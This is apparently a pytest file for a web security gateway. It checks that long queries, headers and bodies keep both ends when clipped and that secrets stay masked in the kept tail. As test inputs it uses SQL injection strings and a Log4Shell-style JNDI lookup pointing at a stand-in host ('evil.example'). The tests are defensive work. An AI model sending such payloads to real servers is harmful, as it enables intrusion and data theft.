"""#185: the Gate keeps the first and the last part of a long value (and of the body), masked, with the cut recorded.

The capture window equals the server's inspection window (detection.web.max_inspect_chars / inspect_tail_chars,
#212), is independent of llm.redaction.max_field_chars (which sizes LLM prompts), and the tail never stores a secret
that the masking would have hidden in the head: the whole value is masked before it is cut, and the start of a
captured body tail (an arbitrary byte) is trimmed so a half secret cannot slip through.
"""

from __future__ import annotations

import pytest

from tokiwa.config import GateSettings, RedactionSettings, Settings, WebDetectionSettings
from tokiwa.detect.web_common import QUERY, build_view
from tokiwa.gate.capture import (
    BodyCapture,
    EventBuilder,
    Exchange,
    clip_value,
    decode_tail,
    trim_tail_start,
)
from tokiwa.schemas.events import Event

HEAD, TAIL = 8192, 4096


def _exchange(
    *,
    query: str = "",
    body: bytes | None = None,
    headers: list[tuple[bytes, bytes]] | None = None,
    body_limit: int = 4096,
    tail_limit: int = 4096,
    content_type: bytes = b"application/x-www-form-urlencoded",
) -> Exchange:
    raw = [(b"host", b"app.test"), (b"user-agent", b"UA/1"), *(headers or [])]
    if body is not None:
        raw.append((b"content-type", content_type))
    capture = BodyCapture(body_limit, tail_limit)
    if body is not None:
        capture.feed(body)
    capture.complete = True
    ex = Exchange(
        method="POST" if body is not None else "GET",
        scheme="http",
        path="/p",
        query=query,
        raw_headers=raw,
        client_ip="203.0.113.7",
        client_port=40000,
        body=capture,
    )
    ex.status = 200
    return ex


def _build(ex: Exchange, **kwargs: object) -> Event:
    builder = EventBuilder(
        sensor_id="g", capture_body_bytes=ex.body.limit, redaction=RedactionSettings(), **kwargs
    )  # type: ignore[arg-type]
    (event,) = builder.build(ex)
    return event


def test_gate_window_equals_the_server_window() -> None:
    """When they match, the server's clip removes exactly the Gate's marker and keeps both ends intact."""
    gate, web = GateSettings(), WebDetectionSettings()
    assert gate.capture_field_chars == web.max_inspect_chars == HEAD
    assert gate.capture_tail_chars == web.inspect_tail_chars == TAIL
    builder = EventBuilder(sensor_id="g", capture_body_bytes=4096, redaction=RedactionSettings())
    assert (builder.capture_field_chars, builder.capture_tail_chars) == (HEAD, TAIL)


def test_clip_value() -> None:
    assert clip_value("abc", 8, 4) == ("abc", 0)
    assert clip_value("a" * 12, 8, 4) == ("a" * 12, 0)  # exactly head + tail: whole
    assert clip_value("H" * 8 + "m" * 5 + "T" * 4, 8, 4) == (
        "H" * 8 + "...[truncated 5 chars]..." + "T" * 4,
        5,
    )
    assert clip_value("H" * 8 + "m" * 5, 8, 0) == ("H" * 8 + "...[truncated 5 chars]", 5)


def test_a_long_query_keeps_both_ends_and_the_server_reads_them_separately(settings: Settings) -> None:
    query = "pad=" + "p" * 20_000 + "&q=1%27%20UNION%20SELECT%20password"
    event = _build(_exchange(query=query))
    shown = event.http.query if event.http else None
    assert shown is not None
    omitted = len(query) - HEAD - TAIL
    assert shown == query[:HEAD] + f"...[truncated {omitted} chars]..." + query[-TAIL:]
    assert "gate:truncated" in event.tags and event.labels["gate.truncated"] == f"query:{omitted}"
    # The server's window is the same: it drops the marker and inspects the two ends as separate targets.
    view = build_view(event, settings.detection.web.max_inspect_chars, settings.detection.web)
    assert view is not None
    targets = [t for t in view.targets if t.location == QUERY]
    assert [(t.param, t.raw[:6], t.raw[-8:]) for t in targets[:1]] == [("pad", "pad=pp", "pppppppp")]
    assert any(t.param == "q" and "union select" in t.lower for t in targets)
    assert not any("truncated" in t.raw for t in targets)


def test_the_cut_does_not_depend_on_the_llm_field_limit() -> None:
    """llm.redaction.max_field_chars (prompt size) must not shorten what the event keeps (and the reverse)."""
    long_path_query = "q=" + "a" * 5000
    for llm_limit in (100, 2048, 0):
        builder = EventBuilder(
            sensor_id="g",
            capture_body_bytes=4096,
            redaction=RedactionSettings(max_field_chars=llm_limit),
        )
        (event,) = builder.build(_exchange(query=long_path_query))
        assert event.http is not None and event.http.query == long_path_query
    smaller = EventBuilder(
        sensor_id="g",
        capture_body_bytes=4096,
        redaction=RedactionSettings(),
        capture_field_chars=64,
        capture_tail_chars=0,
    )
    (event,) = smaller.build(_exchange(query=long_path_query))
    assert event.http is not None and event.http.query == long_path_query[:64] + "...[truncated 4938 chars]"


def test_long_header_values_and_user_agent_are_cut_to_the_same_window() -> None:
    ua = "U" * 20_000 + "${jndi:ldap://evil.example/a}"
    ex = _exchange(headers=[(b"x-note", b"n" * 20_000 + b"END")])
    ex.raw_headers = [(k, v) for k, v in ex.raw_headers if k != b"user-agent"] + [
        (b"user-agent", ua.encode())
    ]
    event = _build(ex)
    http = event.http
    assert http is not None and http.user_agent is not None
    assert http.user_agent.endswith("${jndi:ldap://evil.example/a}") and "...[truncated " in http.user_agent
    assert http.headers["x-note"].endswith("nnnEND")
    assert event.labels["gate.truncated"].startswith("header:user-agent:")


# --- body tail ---------------------------------------------------------------------------------------------


def test_body_capture_tail_ring() -> None:
    cap = BodyCapture(4, 4)
    for chunk in (b"AB", b"CDEF", b"GHIJ", b"KL"):
        cap.feed(chunk)
    cap.complete = True
    assert (cap.head, cap.tail, cap.size, cap.gap) == (b"ABCD", b"IJKL", 12, 4)
    assert cap.prefix == b"ABCD"  # something lies between: the tail is separate
    assert cap.truncated

    whole = BodyCapture(4, 4)
    whole.feed(b"ABCDEFG")
    whole.complete = True
    assert (whole.gap, whole.tail, whole.prefix, whole.truncated) == (0, b"", b"ABCDEFG", False)

    head_only = BodyCapture(4)  # the old behaviour
    head_only.feed(b"ABCDEFGH")
    head_only.complete = True
    assert (head_only.prefix, head_only.tail, head_only.gap, head_only.truncated) == (b"ABCD", b"", 4, True)

    off = BodyCapture(0, 4096)  # capture_body_bytes = 0 turns capture off, the tail included
    off.feed(b"ABCD")
    assert off.prefix == b"" and off.tail == b"" and off.tail_limit == 0


def test_a_body_that_fits_in_head_plus_tail_is_stored_whole() -> None:
    body = b"a=" + b"x" * 6000 + b"&b=1"
    event = _build(_exchange(body=body))
    assert event.http is not None and event.http.request_body == body.decode()
    assert "gate:truncated" not in event.tags


def test_the_end_of_a_long_body_is_stored_with_a_marker() -> None:
    body = b"a=" + b"x" * 20_000 + b"&q=" + b"1' OR '1'='1"
    event = _build(_exchange(body=body))
    assert event.http is not None and event.http.request_body is not None
    shown = event.http.request_body
    assert shown.startswith("a=" + "x" * 4094 + "...[truncated ")
    assert shown.endswith("&q=1' OR '1'='1")
    gap = len(body) - 4096 - 4096
    assert event.labels["gate.truncated"] == f"body:{gap}"
    left_out = int(shown.split("...[truncated ")[1].split(" bytes]")[0])
    assert gap <= left_out <= gap + 256  # the dropped partial token at the start of the tail is counted too
    assert event.http.request_body_size == len(body)


def test_no_tail_for_encoded_or_binary_bodies() -> None:
    import gzip

    payload = gzip.compress(b"a=" + b"x" * 20_000 + b"&q=1' OR 1=1--")
    encoded = _exchange(body=payload, headers=[(b"content-encoding", b"gzip")], body_limit=64)
    event = _build(encoded)
    assert event.http is not None
    assert "...[truncated" not in (event.http.request_body or "")  # head only, as before
    binary = _exchange(body=bytes(range(256)) * 100, content_type=b"application/octet-stream", body_limit=64)
    assert _build(binary).http is not None and _build(binary).http.request_body is None  # type: ignore[union-attr]
    # A binary tail after a textual head: the textual check runs on the tail itself.
    mixed = _exchange(body=b"a=" + b"x" * 200 + bytes(range(256)) * 40, content_type=b"", body_limit=64)
    shown = _build(mixed).http.request_body  # type: ignore[union-attr]
    assert shown is not None and "...[truncated" not in shown


def test_decode_tail_drops_the_cut_character() -> None:
    text = "日本語です".encode()
    assert decode_tail(text[1:]) == ("本語です", 2)  # 2 continuation bytes of the cut first character
    assert decode_tail(b"abc") == ("abc", 0)


# --- masking and the tail ---------------------------------------------------------------------------------

VALUE = "S3cr3tV4lueXYZ0123"
FORMS = {
    "form": f"&password={VALUE}&x=1",
    "json": f'{{"a":1,"password":"{VALUE}","b":2}}',
    "yaml": f"\npassword: {VALUE}\nnext: 1\n",
    "token": f"&api_key={VALUE}&x=1",
    "bearer": f" Authorization: Bearer {VALUE} ",
    "basic": f" Authorization: Basic {VALUE} ",
}


def _window_fragments(value: str) -> list[str]:
    return [value[i : i + 5] for i in range(len(value) - 4)]


@pytest.mark.parametrize("name", sorted(FORMS))
def test_a_secret_is_masked_in_the_tail_wherever_the_capture_starts(name: str) -> None:
    """The tail starts at an arbitrary byte of a secret's key or value: no part of the value is stored."""
    form = FORMS[name]
    tail_limit = 120
    leaked: list[tuple[int, str]] = []
    for k in range(len(form) + 1):  # the tail starts k characters into the form
        post = "z" * (tail_limit - (len(form) - k))
        body = "H" * 16 + "G" * 300 + form + post
        ex = _exchange(body=body.encode(), body_limit=16, tail_limit=tail_limit)
        assert ex.body.tail == body.encode()[-tail_limit:]
        shown = _build(ex).http.request_body or ""  # type: ignore[union-attr]
        assert "...[truncated " in shown
        marker_end = shown.index("]...") + 4
        tail_text = shown[marker_end:]
        leaked += [(k, f) for f in _window_fragments(VALUE) if f in tail_text]
    assert not leaked, leaked[:5]


@pytest.mark.parametrize("name", sorted(FORMS))
def test_a_secret_inside_the_tail_gets_the_usual_masking(name: str) -> None:
    """Not at the start of the tail: the same masking as for the head applies."""
    form = FORMS[name]
    body = "H" * 16 + "G" * 300 + "lead lead lead lead " + form + "z" * 50
    ex = _exchange(body=body.encode(), body_limit=16, tail_limit=len(form) + 70)
    shown = _build(ex).http.request_body or ""  # type: ignore[union-attr]
    assert "...[truncated " in shown
    assert VALUE not in shown and "[REDACTED:" in shown.split("]...", 1)[1]
    head_only = _build(_exchange(body=(form + "z" * 50).encode(), body_limit=4096)).http.request_body or ""  # type: ignore[union-attr]
    assert VALUE not in head_only  # the same text in the head is masked by the same rules


def test_a_private_key_whose_begin_line_is_in_the_omitted_part_is_masked() -> None:
    lines = [("MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC" + f"{i:04d}")[:64] for i in range(40)]
    pem = "-----BEGIN PRIVATE KEY-----\n" + "\n".join(lines) + "\n-----END PRIVATE KEY-----\n"
    tail_limit = 900
    body = "H" * 16 + "G" * 100 + pem + "tail text after the key"
    ex = _exchange(body=body.encode(), body_limit=16, tail_limit=tail_limit, content_type=b"text/plain")
    assert "BEGIN" not in ex.body.tail.decode()  # the BEGIN line is in the omitted part
    shown = _build(ex).http.request_body or ""  # type: ignore[union-attr]
    assert "MIIEvQIBADAN" not in shown and "[REDACTED:private_key]" in shown
    assert shown.endswith("tail text after the key")


def test_trim_tail_start_unit() -> None:
    assert trim_tail_start("ord=hunter2&x=1") == ("x=1", "ord=hunter2&")
    assert trim_tail_start('ord":"hunter2","b":2}')[0] == ',"b":2}'
    rest, dropped = trim_tail_start("word: hunter2\nnext: 1")
    assert rest == "next: 1" and "hunter2" in dropped
    rest, dropped = trim_tail_start("plain words here")
    assert rest == "words here" and dropped == "plain "
    rest, _ = trim_tail_start("A" * 1000)  # a token with no end: cut after the lead limit
    assert len(rest) == 1000 - 256
